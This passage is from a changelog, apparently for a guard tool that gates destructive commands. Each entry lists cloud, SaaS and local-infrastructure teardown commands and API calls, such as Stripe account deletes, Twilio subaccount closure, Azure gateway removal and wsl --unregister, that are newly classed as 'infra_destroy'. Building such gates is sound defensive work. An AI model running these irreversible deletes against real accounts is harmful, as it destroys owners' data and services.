- Corpus: 2745/2745 attacks blocked
  (8 new), 0/2767 benign controls
  blocked (11 new).

## 0.21.313 - 2026-12-24

Twilio and SendGrid teardown ran
ungated in its REST and CLI
spellings: POST
/2010-04-01/Accounts/<sid>.json with
Status=closed on a twilio host (and
the twilio api:core:accounts:update
--status closed CLI mirror) now
gates as infra_destroy, as do
DELETE .../IncomingPhoneNumbers/
<PN>.json, DELETE /v1/Services/<sid>
on the messaging host, DELETE
/v3/subusers/<name>, and DELETE
/v3/partners/accounts/<id> on a
sendgrid host. The first permanently
closes the subaccount and releases
every phone number in it; the
number release returns a production
number to the pool for
reassignment; the Messaging Service
delete also deletes its A2P 10DLC
campaign, halting US messaging
until re-registration; the SendGrid
deletes permanently remove that
tenant estate. Suspended/active
subaccount updates, subuser
disable, scoped subresource
deletes, reads, and the same path
shapes on a generic host stay
allowed.

- Corpus: 2737/2737 attacks blocked
  (11 new), 0/2756 benign controls
  blocked (16 new).

## 0.21.312 - 2026-12-24

Stripe teardown ran ungated in its
REST spellings: DELETE
/v1/accounts/<id> on a stripe host now
gates as infra_destroy, as do POST
/v2/core/accounts/<id>/close and
DELETE /v1/customers/<id>. The first
permanently deletes the Connect
managed account (live only at zero
balance, exactly the accidental
teardown state); the second closes the
v2 account and removes access to it
and its associated resources; the
third permanently deletes the
customer, immediately cancelling any
active subscriptions and removing card
details. Reads, immediate subscription
cancel (routine billing ops),
cancel_at_period_end updates, scoped
subresource deletes, and the same path
shapes on a generic host stay allowed.

- Corpus: 2726/2726 attacks blocked
  (8 new), 0/2740 benign controls
  blocked (11 new).

## 0.21.311 - 2026-12-24

Identity-provider teardown ran
ungated in its REST spellings:
DELETE /api/v1/tenants/<id> on an
auth0 Teams host, DELETE
/api/v2/clients/<id> on an auth0
tenant host, and DELETE
/api/v1/apps/<id> on an okta host
now gate as infra_destroy. The
first deletes the whole tenant
with its users, connections, and
actions (only Production-tagged
tenants are vendor-protected);
the second deletes the
application and its related
configuration; the third deletes
the deactivated application and
its login surface. Reads,
single-user deletes, session and
token revocation,
organization-client
disassociation, scoped
subresource deletes, and the
same path shapes on a generic
host stay allowed.

- Corpus: 2718/2718 attacks blocked
  (8 new), 0/2729 benign controls
  blocked (11 new).

## 0.21.310 - 2026-12-24

PostHog teardown ran ungated in
its REST spellings: DELETE
/api/organizations/<id> on a
posthog host now gates as
infra_destroy, as does DELETE
/api/organizations/<id>/projects/<id>.
The first deletes the whole
organization with every project
and event under it; the second
deletes the whole project with
its events and recordings. Reads,
scoped deletes (one person, flag,
or member), and the same path
shapes on a generic host stay
allowed.

- Corpus: 2710/2710 attacks blocked
  (7 new), 0/2718 benign controls
  blocked (8 new).

## 0.21.309 - 2026-12-24

PaaS project teardown ran ungated
in its REST spellings: DELETE
/v9/projects/<id> on a vercel
host, /api/v1/sites/<id> on a
netlify host, /apps/<app> on a
heroku host, /v1/projects/<ref>
on a supabase host, and
/v1/apps/<app> on the Fly Machines
API host now gate as
infra_destroy, matching the CLI
forms (vercel project rm, netlify
sites:delete, heroku apps:destroy,
supabase projects delete, fly apps
destroy). Each deletes the whole
project, site, or app with its
deployments and data. Reads,
scoped subresource deletes (one
deployment, deploy, dyno,
function, or secret), and the same
path shapes on a generic host stay
allowed.

- Corpus: 2703/2703 attacks blocked
  (10 new), 0/2710 benign controls
  blocked (15 new).

## 0.21.308 - 2026-12-24

NIC and public-IP teardown ran
ungated: aws ec2 release-address
and delete-network-interface, az
network nic delete and public-ip
delete, and gcloud compute
addresses delete now gate as
infra_destroy, with their
PowerShell spellings
(Remove-AzNetworkInterface,
Remove-AzPublicIpAddress,
Remove-EC2Address,
Remove-EC2NetworkInterface) and
REST spellings (ARM DELETE for
Microsoft.Network
networkInterfaces and
publicIPAddresses, Compute API
DELETE for global and regional
addresses and forwardingRules).
Releasing the address returns it
to the pool with no guaranteed
recovery. Disassociate moves,
reads, generic-host REST shapes,
dry runs, and -WhatIf previews
stay allowed.

- Corpus: 2693/2693 attacks blocked
  (20 new), 0/2695 benign controls
  blocked (16 new).

## 0.21.307 - 2026-12-24

Instance and disk teardown
remainders ran ungated in their
PowerShell and REST spellings:
Remove-EC2Instance, Stop-EC2Instance
with -Terminate, Remove-EC2Volume,
and Remove-AzDisk, ARM DELETE for
Microsoft.Compute disks and
virtualMachines, and Compute API
DELETE for zonal instances, zonal
disks, and regional disks now gate
as infra_destroy, matching the
already gated CLI forms. A plain
Stop-EC2Instance, stop-instances,
instances stop, reads, generic-host
REST shapes, and -WhatIf previews
stay allowed.

- Corpus: 2673/2673 attacks blocked
  (9 new), 0/2679 benign controls
  blocked (10 new).

## 0.21.306 - 2026-12-24

Launch template and VM teardown
remainders ran ungated: aws ec2
delete-launch-template (which
deletes every version) and
delete-launch-template-versions,
gcloud compute instance-templates
delete including alpha/beta and
regional forms, the Compute REST
DELETE forms for global and
regional instanceTemplates, and
Remove-AzVM, the PowerShell
spelling of the already gated
az vm delete, now gate as
infra_destroy. Describe/list,
modify-launch-template default
changes, --dry-run, generic-host
REST shapes, and -WhatIf previews
stay allowed.

- Corpus: 2664/2664 attacks blocked
  (11 new), 0/2669 benign controls
  blocked (10 new).

## 0.21.305 - 2026-12-24

Azure Compute Gallery version
teardown ran ungated: az sig
image-version delete (including
the --ids form) and gallery-
application version delete, the
Remove-AzGalleryImageVersion and
Remove-AzGalleryApplicationVersion
PowerShell forms, and the ARM REST
DELETE forms for gallery image and
application versions now gate as
infra_destroy. Image-version
deletion is permanent when the
gallery has soft delete off or
soft delete is bypassed, and VM
Apps versions have no soft-delete
recovery. Empty gallery and
definition deletes, show/list,
undelete, generic-host REST shapes,
and -WhatIf previews stay allowed.
CITATION.cff, missed by the
0.21.304 bump, is back in step.

- Corpus: 2653/2653 attacks blocked
  (10 new), 0/2659 benign controls
  blocked (10 new).

## 0.21.304 - 2026-12-24

Snapshot and machine image
remainders ran ungated:
Remove-AzSnapshot, Remove-AzImage,
and Remove-EC2Snapshot in
PowerShell, Unregister-EC2Image
and aws ec2 deregister-image
when they delete the associated
snapshots, and the ARM and GCP
Compute REST DELETE forms for
snapshots and images now gate as
infra_destroy. Plain deregistration
without snapshot deletion, reads,
generic-host REST shapes, --dry-run,
and -WhatIf previews stay allowed.

- Corpus: 2643/2643 attacks blocked
  (10 new), 0/2649 benign controls
  blocked (10 new).

## 0.21.303 - 2026-12-24

Account, project and backup
protection remainders ran
ungated: Disable-AzSubscription,
gcloud resource-manager liens
delete, the Resource Manager
REST DELETE of a GCP project,
aws backup delete-backup-vault-
lock-configuration, az backup
protection disable with
--delete-backup-data true, and
the Recovery Services
PowerShell forms that remove
recovery points now gate as
infra_destroy. Plain backup
disable without data deletion,
reads, generic-host REST
shapes, and -WhatIf previews
stay allowed.

- Corpus: 2633/2633 attacks blocked
  (8 new), 0/2639 benign controls
  blocked (8 new).

## 0.21.302 - 2026-12-24

IaC stack teardown remainders
ran ungated: aws cloudformation
delete-stack-instances without
--retain-stacks, gcloud
deployment-manager deployments
delete (incl. beta) without
--delete-policy=abandon, az
stack group/sub/mg delete with
--action-on-unmanage deleteAll
or deleteResources, and the
Remove-Az*DeploymentStack
PowerShell forms with
-ActionOnUnmanage DeleteAll or
DeleteResources now gate as
infra_destroy. Retain, abandon,
and detach forms, the empty
delete-stack-set container
delete, az deployment delete
(history record only), reads,
and -WhatIf previews stay
allowed.

- Corpus: 2625/2625 attacks blocked
  (10 new), 0/2631 benign controls
  blocked (10 new).

## 0.21.301 - 2026-12-24

Domain registration, private CA
and config-store teardown
remainders ran ungated: the ARM
DELETE of Microsoft.
DomainRegistration domains,
aws acm-pca delete-certificate-
authority, gcloud privateca
roots and subordinates delete
(incl. alpha), the privateca
REST DELETE, az appconfig
delete and purge, the Remove-
AzAppConfigurationStore and
Clear-AzAppConfigurationDeleted-
Store PowerShell forms, and
gcloud runtime-config configs
delete now gate as
infra_destroy. Reads, dead GCP
registration cleanup, empty
pool deletes, scoped key and
variable deletes, leaf SSM
parameter deletes, -WhatIf
previews, and the same ARM and
REST shapes on a generic host
stay allowed.

- Corpus: 2615/2615 attacks blocked
  (11 new), 0/2621 benign controls
  blocked (13 new).

## 0.21.300 - 2026-12-24

AWS Lightsail and Azure DNS
zone teardown remainders ran
ungated: aws lightsail delete-
relational-database, delete-
domain, delete-load-balancer,
delete-container-service,
delete-bucket, delete-disk and
delete-distribution, az network
private-dns zone delete, the
Remove-AzDnsZone and Remove-
AzPrivateDnsZone PowerShell
forms, and the ARM DELETE of
Microsoft.Network dnsZones and
privateDnsZones now gate as
infra_destroy. Reads, scoped
record, image and certificate
deletes, -WhatIf previews, and
the same ARM shapes on a
generic host stay allowed.

- Corpus: 2604/2604 attacks blocked
  (12 new), 0/2608 benign controls
  blocked (10 new).

## 0.21.299 - 2026-12-24

AWS Global Accelerator custom-
routing and Azure Traffic
Manager profile teardown
remainders ran ungated: aws
globalaccelerator delete-
custom-routing-accelerator,
the Remove-AzTrafficManager-
Profile PowerShell form, and
the ARM DELETE of Microsoft.
Network trafficmanagerprofiles
now gate as infra_destroy.
Reads, --dry-run previews,
scoped Traffic Manager
endpoint deletes, and -WhatIf
previews stay allowed.

- Corpus: 2592/2592 attacks blocked
  (3 new), 0/2598 benign controls
  blocked (8 new).

## 0.21.298 - 2026-12-24

AWS Transit Gateway and Azure
Route Server teardown ran
ungated: aws ec2 delete-transit-
gateway, az network routeserver
delete (including the --ids
form), and the Remove-
AzRouteServer PowerShell form
now gate as infra_destroy.
Reads, --dry-run previews,
scoped Transit Gateway
attachment and route-table
deletes, Route Server peering
deletes, and -WhatIf previews
stay allowed.

- Corpus: 2589/2589 attacks blocked
  (4 new), 0/2590 benign controls
  blocked (8 new).

## 0.21.297 - 2026-12-23

AWS Direct Connect and Azure
Virtual WAN teardown ran
ungated: aws directconnect
delete-connection, delete-
direct-connect-gateway, delete-
lag, and delete-interconnect, az
network vwan delete, az network
vhub delete (including the --ids
form), and az network vpn-
gateway delete, the Remove-
AzVpnGateway and Remove-
AzExpressRouteGateway PowerShell
forms, and the ARM DELETE of
Microsoft.Network virtualWans,
virtualHubs, vpnGateways, and
expressRouteGateways resources
on a management host now gate as
infra_destroy. Reads, scoped
virtual interface, BGP peer,
gateway association, and hub
connection deletes, -WhatIf
previews, and the same shapes on
a generic host stay allowed.

- Corpus: 2585/2585 attacks blocked
  (14 new), 0/2582 benign controls
  blocked (17 new).

## 0.21.296 - 2026-12-23

Azure VPN gateway,
ExpressRoute circuit, GCP
Cloud VPN gateway, and Cloud
Interconnect teardown ran
ungated: az network vnet-
gateway delete (including the
--ids form), az network
express-route delete, gcloud
compute vpn-gateways delete,
gcloud compute target-vpn-
gateways delete, gcloud
compute interconnects delete,
the Remove-
AzVirtualNetworkGateway and
Remove-AzExpressRouteCircuit
PowerShell forms, and the ARM
DELETE of Microsoft.Network
virtualNetworkGateways and
expressRouteCircuits resources
on a management host now gate
as infra_destroy. Reads,
gateway resets, scoped VPN
connection, local gateway,
peering, tunnel, and VLAN
attachment deletes, -WhatIf
previews, and the same shapes
on a generic host stay
allowed.

- Corpus: 2571/2571 attacks blocked
  (11 new), 0/2565 benign controls
  blocked (20 new).

## 0.21.295 - 2026-12-23

Azure Bastion, Azure NAT
gateway, and GCP Cloud NAT /
Cloud Router teardown ran
ungated: az network bastion
delete (including the --ids
form), az network nat gateway
delete, gcloud compute routers
nats delete, gcloud compute
routers delete, the
Remove-AzBastion and
Remove-AzNatGateway PowerShell
forms, and the ARM DELETE of
Microsoft.Network bastionHosts
and natGateways resources on a
management host now gate as
infra_destroy. Reads, Bastion
session connects, subnet NAT
detach updates, one BGP peer
removal, -WhatIf previews, and
the same shapes on a generic
host stay allowed.

- Corpus: 2560/2560 attacks blocked
  (10 new), 0/2545 benign controls
  blocked (16 new).

## 0.21.294 - 2026-12-23

Azure Firewall and GCP network
firewall policy teardown
remainders ran ungated: az
network firewall policy delete,
gcloud compute
network-firewall-policies
delete, the Remove-AzFirewall
and Remove-AzFirewallPolicy
PowerShell forms, the ARM
DELETE of Microsoft.Network
azureFirewalls and
firewallPolicies resources on a
management host, and the
Compute Engine firewallPolicies
REST DELETE now gate as
infra_destroy alongside the
already-gated az network
firewall delete and gcloud
compute firewall-policies
delete forms. Reads, scoped
rule and association deletes,
-WhatIf previews, and the same
shapes on a generic host stay
allowed.

- Corpus: 2550/2550 attacks blocked
  (9 new), 0/2529 benign controls
  blocked (14 new).

## 0.21.293 - 2026-12-23

Azure Application Gateway
teardown remainders ran
ungated: the ARM DELETE of a
Microsoft.Network
applicationGateways resource
on a management host and the
Remove-AzApplicationGateway
and
Remove-AzApplicationGatewayFirewallPolicy
PowerShell forms now gate as
infra_destroy alongside the
already-gated az and gcloud
forms. Reads, scoped listener
deletes, -WhatIf previews, and
the same shape on a generic
host stay allowed.

- Corpus: 2541/2541 attacks blocked
  (3 new), 0/2515 benign controls
  blocked (10 new).

## 0.21.292 - 2026-12-23

Azure Front Door and Cloud
Armor teardown remainders ran
ungated: the ARM DELETE of a
Microsoft.Cdn profile on a
management host, the
Remove-AzFrontDoorCdnProfile,
Remove-AzFrontDoor, and
Remove-AzFrontDoorWafPolicy
PowerShell forms, and the
global and regional Cloud
Armor securityPolicies DELETEs
on googleapis hosts now gate
as infra_destroy alongside the
already-gated az and gcloud
forms. Reads, scoped endpoint
and origin deletes, the
removeRule POST, -WhatIf
previews, and the same shapes
on generic hosts stay allowed.

- Corpus: 2538/2538 attacks blocked
  (7 new), 0/2505 benign controls
  blocked (10 new).

## 0.21.291 - 2026-12-23

AWS WAF and Shield teardown
gaps ran ungated: Shield
delete-subscription (removes
Shield Advanced from the whole
account), WAFv2
delete-regex-pattern-set and
disassociate-web-acl (leaves the
resource unprotected), and the
classic waf-regional
delete-web-acl now gate as
infra_destroy alongside the
already-gated web ACL, IP set,
rule group, and protection
deletes. Reads, create-protection,
associate-web-acl, and scoped
logging/API-key deletes stay
allowed.

- Corpus: 2531/2531 attacks blocked
  (4 new), 0/2495 benign controls
  blocked (7 new).

## 0.21.290 - 2026-12-23

Gcore, CDN77, and Cloudflare
ruleset teardown ran ungated:
the Gcore CDN resource DELETE
on gcore hosts, the CDN77
resource DELETE on cdn77 hosts,
and the Cloudflare account and
zone ruleset DELETEs (every
version of the ruleset) on
cloudflare hosts now gate.
Reads, cache purge jobs, scoped
rule deletes, single-rule and
single-version ruleset deletes,
dry_run previews, and the same
path shapes on generic hosts
stay allowed.

- Corpus: 2527/2527 attacks blocked
  (4 new), 0/2488 benign controls
  blocked (11 new).

## 0.21.289 - 2026-12-23

BunnyCDN and KeyCDN teardown ran
ungated: the Bunny pull zone,
storage zone, and DNS zone
DELETEs on bunny hosts and the
KeyCDN zone DELETE on keycdn
hosts now gate. Reads, cache
purges (including the KeyCDN
DELETE purge forms), scoped
edge-rule, record, and alias
deletes, and the same path shapes
on generic hosts stay allowed.

- Corpus: 2523/2523 attacks blocked
  (4 new), 0/2477 benign controls
  blocked (10 new).

## 0.21.288 - 2026-12-23

Fastly, Akamai, and Imperva
teardown ran ungated: the Fastly
service DELETE on fastly hosts,
the Akamai /papi/v1/ property and
include DELETEs, and the Imperva
site delete forms (v1 POST and
sites-mgmt v3 DELETE) on imperva
hosts now gate. Reads, cache
purges, version-scoped config
deletes, cancelling a pending
activation, site config, scoped
domain deletes, and the same path
shapes on generic hosts stay
allowed.

- Corpus: 2519/2519 attacks blocked
  (5 new), 0/2467 benign controls
  blocked (10 new).

## 0.21.287 - 2026-12-23

Cloudflare, IBM API Connect, and
WSO2 teardown ran ungated: the
Cloudflare zone DELETE on
cloudflare hosts, apic
products:delete and
products:clear, and the WSO2
publisher API DELETE now gate.
Wrangler whole-resource deletes
were already gated. Reads, scoped
DNS record deletes, cache purges,
apic reads and local config, bare
/apis shapes, and the same zone
shape on a generic host stay
allowed.

- Corpus: 2514/2514 attacks blocked
  (4 new), 0/2457 benign controls
  blocked (8 new).

## 0.21.286 - 2026-12-23

Azure API Management teardown
ran ungated past the CLI delete:
az apim deletedservice purge,
the ARM REST service DELETE and
deleted-service purge DELETE on
management hosts, and the
PowerShell Remove-AzApiManagement
cmdlet now gate. Reads, scoped
api, operation, and product
deletes, the -WhatIf preview, and
the same REST shape on a generic
host stay allowed.

- Corpus: 2510/2510 attacks blocked
  (6 new), 0/2449 benign controls
  blocked (8 new).

## 0.21.285 - 2026-12-23

Tyk and Gravitee teardown ran
ungated: the Tyk Dashboard API,
OAS API, and streams API DELETEs
on tyk hosts, the Tyk Gateway
/tyk/apis DELETEs on any host, and
the Gravitee APIM management API
deletes in both the plain and v4
forms now gate. Reads, scoped OAuth
client, cache, and plan deletes,
and the bare Dashboard shape on a
generic host stay allowed.

- Corpus: 2504/2504 attacks blocked
  (7 new), 0/2441 benign controls
  blocked (8 new).

## 0.21.284 - 2026-12-23

Kong and Apigee teardown ran
ungated: the Kong Konnect gateway
and mesh control-plane DELETEs on
konghq hosts and the kongctl
declarative delete from a config
file or saved plan, plus the Apigee
environment and API proxy DELETEs
on apigee hosts, now gate. Reads,
the kongctl --dry-run form, scoped
token, revision, and
envgroup-attachment deletes, and
the same path shapes on generic
hosts stay allowed.

- Corpus: 2497/2497 attacks blocked
  (6 new), 0/2433 benign controls
  blocked (8 new).

## 0.21.283 - 2026-12-23

Boomi, MuleSoft, and Celigo teardown
ran ungated: the Boomi Atom and
Environment DELETEs on boomi hosts
(including the ?method=DELETE GET
spelling), the MuleSoft Anypoint CLI
application, asset, environment, VPC,
and API deletes in both v4 colon and
v3 space spellings plus the Exchange,
hybrid application, and API Manager
DELETEs on mulesoft hosts, and the
Celigo connection, flow, integration,
export, and import DELETEs on
integrator hosts now gate. Reads,
scoped attachment, page, contract,
and state deletes, recycle-bin
restores, and the same path shapes
on generic hosts stay allowed.

- Corpus: 2491/2491 attacks blocked
  (13 new), 0/2425 benign controls
  blocked (12 new).

## 0.21.282 - 2026-12-23

Workato and SnapLogic teardown ran
ungated: the API-only Workato recipe
DELETEs (Developer and Embedded APIs)
on workato hosts and the SnapLogic
project, space, and APIM API DELETEs
on snaplogic hosts now gate. API
reads, stopping a recipe, scoped ACL
and group deletes, and the same DELETE
path shapes on generic hosts stay
allowed.

- Corpus: 2478/2478 attacks blocked
  (6 new), 0/2413 benign controls
  blocked (7 new).

## 0.21.281 - 2026-12-23

Segment and Informatica IICS teardown
ran ungated: the API-only Segment
source, destination, and warehouse
DELETEs on segmentapis hosts and the
Informatica connection, mapping task,
workflow, and dynamic task DELETEs on
informaticacloud hosts now gate. API
reads, disconnecting a warehouse
source, scoped label and config
deletes, and the same DELETE path
shapes on generic hosts stay allowed.

- Corpus: 2472/2472 attacks blocked
  (7 new), 0/2406 benign controls
  blocked (7 new).

## 0.21.280 - 2026-12-23

Estuary, Airbyte Cloud, and Hightouch
teardown ran ungated: flowctl catalog
delete (removes a live capture,
collection, or materialization spec,
cannot be undone) and the API-only
Airbyte Cloud connection, source,
destination, and workspace DELETEs and
Hightouch sync DELETE now gate. Catalog
list, pull-specs, test, and publish,
reading a collection, API reads, and
the same DELETE path shapes on generic
hosts stay allowed.

- Corpus: 2465/2465 attacks blocked
  (6 new), 0/2399 benign controls
  blocked (9 new).

## 0.21.279 - 2026-12-23

dbt Cloud, RudderStack, Stitch, and
Hevo teardown ran ungated: dbt-cloud
project, environment, and job delete
(and job delete-all), rudder-cli
destroy (permanently removes every
CLI-managed workspace resource), and
the API-only Stitch source/destination
and Hevo pipeline DELETEs now gate.
List, get, and job run, plain dbt run,
rudder-cli validate, apply (the normal
deploy path), workspace reads, a
destroy dry run, and API reads stay
allowed.

- Corpus: 2459/2459 attacks blocked
  (9 new), 0/2390 benign controls
  blocked (12 new).

## 0.21.278 - 2026-12-23

Fivetran and Meltano teardown ran
ungated: the fivetran beta delete
family (connection, destination,
group, transformation-project,
transformation, connector-sdk-package,
hybrid-deployment-agent, proxy-agent,
private-link, team, user, webhook,
system-key, and log-service account
and group delete) and meltano state
clear (wipes incremental replication
state, next run full-refreshes) now
gate. List, get, sync, and test,
state reads, plugin and job config
removal, and a plain --full-refresh
run stay allowed.

- Corpus: 2450/2450 attacks blocked
  (12 new), 0/2378 benign controls
  blocked (10 new).

## 0.21.277 - 2026-12-23

Dagu and Airbyte teardown ran
ungated: dagu rm --definition/-d
(deletes the DAG definition), dagu
rm --history/-H without --older-than
(all run history, logs, and
artifacts), dagu cleanup without
--retention-days, and abctl local
uninstall --persisted (removes all
data, cannot be undone) now gate.
Retention-scoped trims, dry runs,
list and status, the bare abctl
uninstall (data kept), install, and
status stay allowed.

- Corpus: 2438/2438 attacks blocked
  (7 new), 0/2368 benign controls
  blocked (8 new).

## 0.21.276 - 2026-12-23

Kestra, Windmill, n8n, and Portainer
teardown ran ungated: kestractl
namespace and flow delete, flows
delete-by-query, executions
delete-by-query --delete-storage,
the flows bulk-update and
namespace-sync --delete sync forms,
legacy kestra flow delete and flow
namespace update without --no-delete,
wmill workspace delete-fork, n8n
user-management:reset and ldap:reset,
and Portainer DELETE /api/stacks/<id>
now gate. Flow listing, one scoped
execution delete, plain executions
delete-by-query, namespace update
--no-delete, wmill workspace remove
(local profile only), n8n export and
deactivate, Portainer reads and
endpoint-connection delete stay
allowed.

- Corpus: 2431/2431 attacks blocked
  (12 new), 0/2360 benign controls
  blocked (11 new).

## 0.21.275 - 2026-12-23

Spacelift, Prefect, and PlanetScale
teardown leftovers ran ungated:
spacectl stack delete (stack and
state, plus everything it manages
with --destroy-resources), prefect
deployment delete (including the
--no-prompt form), pscale database
restore-dump --overwrite-tables,
the pscale api DELETE form of
whole-database delete, and pscale
branch delete --delete-descendants
now gate. Stack list/cancel,
deployment ls/inspect, one scoped
flow-run delete, plain preview
branch delete, api reads and scoped
api deletes, and restore without
the overwrite flag stay allowed.

- Corpus: 2419/2419 attacks blocked
  (7 new), 0/2349 benign controls
  blocked (8 new).

## 0.21.274 - 2026-12-23

Local-dev VM and cluster teardown
leftovers ran ungated: limactl
factory-reset (guest disk wiped
back to a fresh image), the k3d
cluster rm alias, k3d node delete
--all (every node, registries
included with -r), and podman
machine reset (every machine plus
its config and disk images) now
gate. The rest of that family was
already gated. One named k3d node,
limactl snapshot delete and
protect, and machine inspect stay
allowed.

- Corpus: 2412/2412 attacks blocked
  (6 new), 0/2341 benign controls
  blocked (4 new).

## 0.21.273 - 2026-12-23

OpenNebula, UTM, CasaOS, and
Hyper-V teardown ran ungated:
onevm terminate (graceful or
--hard, the VM is deleted either
way) and recover --delete,
oneimage delete, utmctl delete
(no confirmation), casaos-cli
app-management uninstall/down
without the keep-data -n flag,
casaos-uninstall, and Hyper-V
Remove-VM (configuration deleted,
checkpoints merged) now gate.
Poweroff, snapshot deletes, the
-n keep-data uninstall, list and
stop forms, and the Remove-VM
-WhatIf preview stay allowed.
govc datastore.rm of one object
stays allowed as before.

- Corpus: 2406/2406 attacks blocked
  (11 new), 0/2337 benign controls
  blocked (11 new).

## 0.21.272 - 2026-12-23

TrueNAS and WSL teardown ran
ungated: midclt call
pool.dataset.delete (zfs destroy
on the dataset and its data,
recursive form included),
app.delete, and vm.delete now
gate, as does wsl --unregister,
which permanently deletes the
distribution and its whole Linux
filesystem. Middleware query and
info calls, wsl list, terminate,
shutdown, and export forms, and
Linux commands run inside a
distribution stay allowed.

- Corpus: 2395/2395 attacks blocked
  (7 new), 0/2326 benign controls
  blocked (9 new).

## 0.21.271 - 2026-12-23

Self-hosted home-server teardown
ran ungated: yunohost app remove
(deletes the app and its data),
domain remove (also removes apps
installed on the domain with
their data), and user delete
(--purge included), umbreld
client apps.uninstall.mutate
(permanently deletes all app
data; the ssh wrapper form
included), and the CapRover
generic api call to the
appDefinitions/delete path now
gate. List and info reads, user
permission remove, umbreld query
and stop/restart/install calls,
and CapRover api reads and the
deleteImages cleanup path stay
allowed.

- Corpus: 2388/2388 attacks blocked
  (8 new), 0/2317 benign controls
  blocked (13 new).

## 0.21.270 - 2026-12-23

OpenShift oc delete project and
namespace already gated, but
Cloudron, Dapr, Spin, and
wasmCloud teardown ran ungated:
cloudron uninstall, dapr
uninstall -k/--kubernetes
(--all included; bare local
uninstall stays allowed), spin
cloud apps delete, spin aka app
delete, spin cloud sqlite/kv
delete, wash app delete
(--all-undeployed included), and
wash app undeploy --all now gate.
Single wash undeploy, cloudron
stop/restart, dapr list, spin
list and variable delete, and oc
project switches stay allowed.

- Corpus: 2380/2380 attacks blocked
  (12 new), 0/2304 benign controls
  blocked (13 new).

## 0.21.269 - 2026-12-23

Kamal core remove forms were
already gated, but the legacy
mrsk binary (pre-rename, Traefik
instead of proxy) ran ungated:
mrsk remove, app remove,
accessory remove, and traefik
remove now gate, as does
accessory remove_service_directory
on both binaries, which deletes
the accessory data directory.
Deploy, boot, reboot, prune,
registry logout, containers, and
details stay allowed.

- Corpus: 2368/2368 attacks blocked
  (8 new), 0/2291 benign controls
  blocked (8 new).

## 0.21.268 - 2026-12-23

Clever Cloud and Scalingo
teardown ran ungated. clever
delete and addon delete now
gate, as do scalingo destroy
(alias d, global --app/-a can
precede the verb) and
addons-remove. Koyeb apps and
services delete were already
gated. Scoped forms stay
allowed: list reads, restart,
env-var deletes, ps, and logs.

- Corpus: 2360/2360 attacks blocked
  (8 new), 0/2283 benign controls
  blocked (8 new).

## 0.21.267 - 2026-12-23

Xata and Fauna whole-database
teardown ran ungated. xata
project delete and organization
delete now gate, as do fauna
database delete (alias db) and
the legacy delete-database form.
Scoped forms stay allowed: list
reads, branch delete, invitation
deletes, database create, and
scoped key deletes.

- Corpus: 2352/2352 attacks blocked
  (6 new), 0/2275 benign controls
  blocked (8 new).

## 0.21.266 - 2026-12-23

ClickHouse Cloud and Tinybird
teardown ran ungated.
clickhousectl (alias chctl)
cloud clickhouse, ch, postgres,
and service delete now gate, as
do tb workspace delete and the
cloud form of the deprecated
workspace clear alias. Scoped
forms stay allowed: list reads,
stop, the deletion-protection
update, scoped key deletes,
plain local workspace clear,
branch clear and rm, and
workspace members rm. Appwrite
zero delete was already gated.

- Corpus: 2346/2346 attacks blocked
  (8 new), 0/2267 benign controls
  blocked (12 new).

## 0.21.265 - 2026-12-23

Platform.sh, Upsun, and
Pantheon whole-project teardown
ran ungated. platform and upsun
project:delete (including
behind the global --project/-p
flag) and organization:delete
now gate, as does terminus
site:delete. Branch-environment
deactivation stays allowed:
environment:delete and
multidev:delete are the
preview-branch precedent, as do
list reads and scoped domain
deletes.

- Corpus: 2338/2338 attacks blocked
  (6 new), 0/2255 benign controls
  blocked (7 new).

## 0.21.264 - 2026-12-22

Confluent and Upstash teardown
gaps ran ungated. confluent
ksql cluster delete, schema-
registry cluster delete, and
flink compute-pool delete now
gate, as do upstash blob delete
and blob rb --force. Scoped
forms stay allowed: connect
cluster delete (connectors, not
a cluster), flink statement
delete, blob list and dry runs,
and avn project delete (empty
projects only).

- Corpus: 2332/2332 attacks blocked
  (6 new), 0/2248 benign controls
  blocked (8 new).

## 0.21.263 - 2026-12-22

Temporal namespace teardown
ran ungated. tcld namespace
delete (n and d aliases,
including behind the global
--api-key flag), temporal cloud
namespace delete, and temporal
operator namespace delete now
gate, as does the Atlas CLI
singular cluster delete alias.
Scoped forms stay allowed:
namespace get and list,
lifecycle delete-protection,
delete-region, export s3
delete, and atlas cluster list
and pause.

- Corpus: 2326/2326 attacks blocked
  (6 new), 0/2240 benign controls
  blocked (8 new).

## 0.21.262 - 2026-12-22

Kubernetes teardown gaps ran
ungated. okteto namespace
delete now gates, as do flux
delete helmrelease (the helm
uninstall form) and flux delete
source helm, oci, and bucket
(git already gated). Argo CD
app delete --cascade=false is
record-only and now stays
allowed; a bare --cascade, a
stray false positional, or a
later --cascade=true still
gates. Namespace list, okteto
down, flux get and suspend,
and argocd app get stay
allowed.

- Corpus: 2320/2320 attacks blocked
  (9 new), 0/2232 benign controls
  blocked (5 net new).

## 0.21.261 - 2026-12-22

Sevalla and Zeabur teardowns
ran ungated. sevalla apps,
databases, static-sites,
load-balancers, object-storage,
and pipelines delete now gate,
including behind the global
--json and --api-url flags, as
do zeabur project and service
delete, bare or through the
npx zeabur@latest runner.
Scoped project-grouping,
webhook, and api-key deletes,
app suspend, --dry-run forms,
and list reads stay allowed.

- Corpus: 2311/2311 attacks blocked
  (11 new), 0/2227 benign controls
  blocked (8 new).

## 0.21.260 - 2026-12-22

HCP Waypoint, legacy Waypoint,
and Porter teardowns ran
ungated. hcp waypoint
applications/add-ons destroy,
waypoint destroy, waypoint
project destroy, waypoint
server uninstall, and porter
uninstall (including the
installations form) now gate.
Scoped action, credential, and
installation-record deletes and
list/up/logs reads stay allowed.

- Corpus: 2300/2300 attacks blocked
  (8 new), 0/2219 benign controls
  blocked (7 new).

## 0.21.259 - 2026-12-22

Werf teardowns ran ungated.
werf dismiss (purges the Helm
release, and the namespace with
--with-namespace) and werf purge
(deletes all project images in
the registry, including in-use
ones) now gate, including behind
global flags like --dir. Cleanup
(unused images only),
converge/build, managed-images
add, and meta-repo detach stay
allowed.

- Corpus: 2292/2292 attacks blocked
  (5 new), 0/2212 benign controls
  blocked (5 new).

## 0.21.258 - 2026-12-22

Northflank and Qovery teardowns
ran ungated. northflank (nf)
delete project, service, addon,
external-addon, and volume now
gate; scoped secret and context
deletes and reads stay allowed.
qovery environment, application,
container, database, cronjob, and
lifecycle delete now gate, as
does demo destroy with
--delete-qovery-config; a plain
demo destroy (local k3d only),
env var and domain deletes, and
stop/list forms stay allowed.

- Corpus: 2287/2287 attacks blocked
  (12 new), 0/2207 benign controls
  blocked (6 new).

## 0.21.257 - 2026-12-22

Two cluster teardowns ran ungated.
kubectl and oc delete cluster (a
Cluster API Cluster, whose delete
tears down the workload cluster's
infrastructure, including the
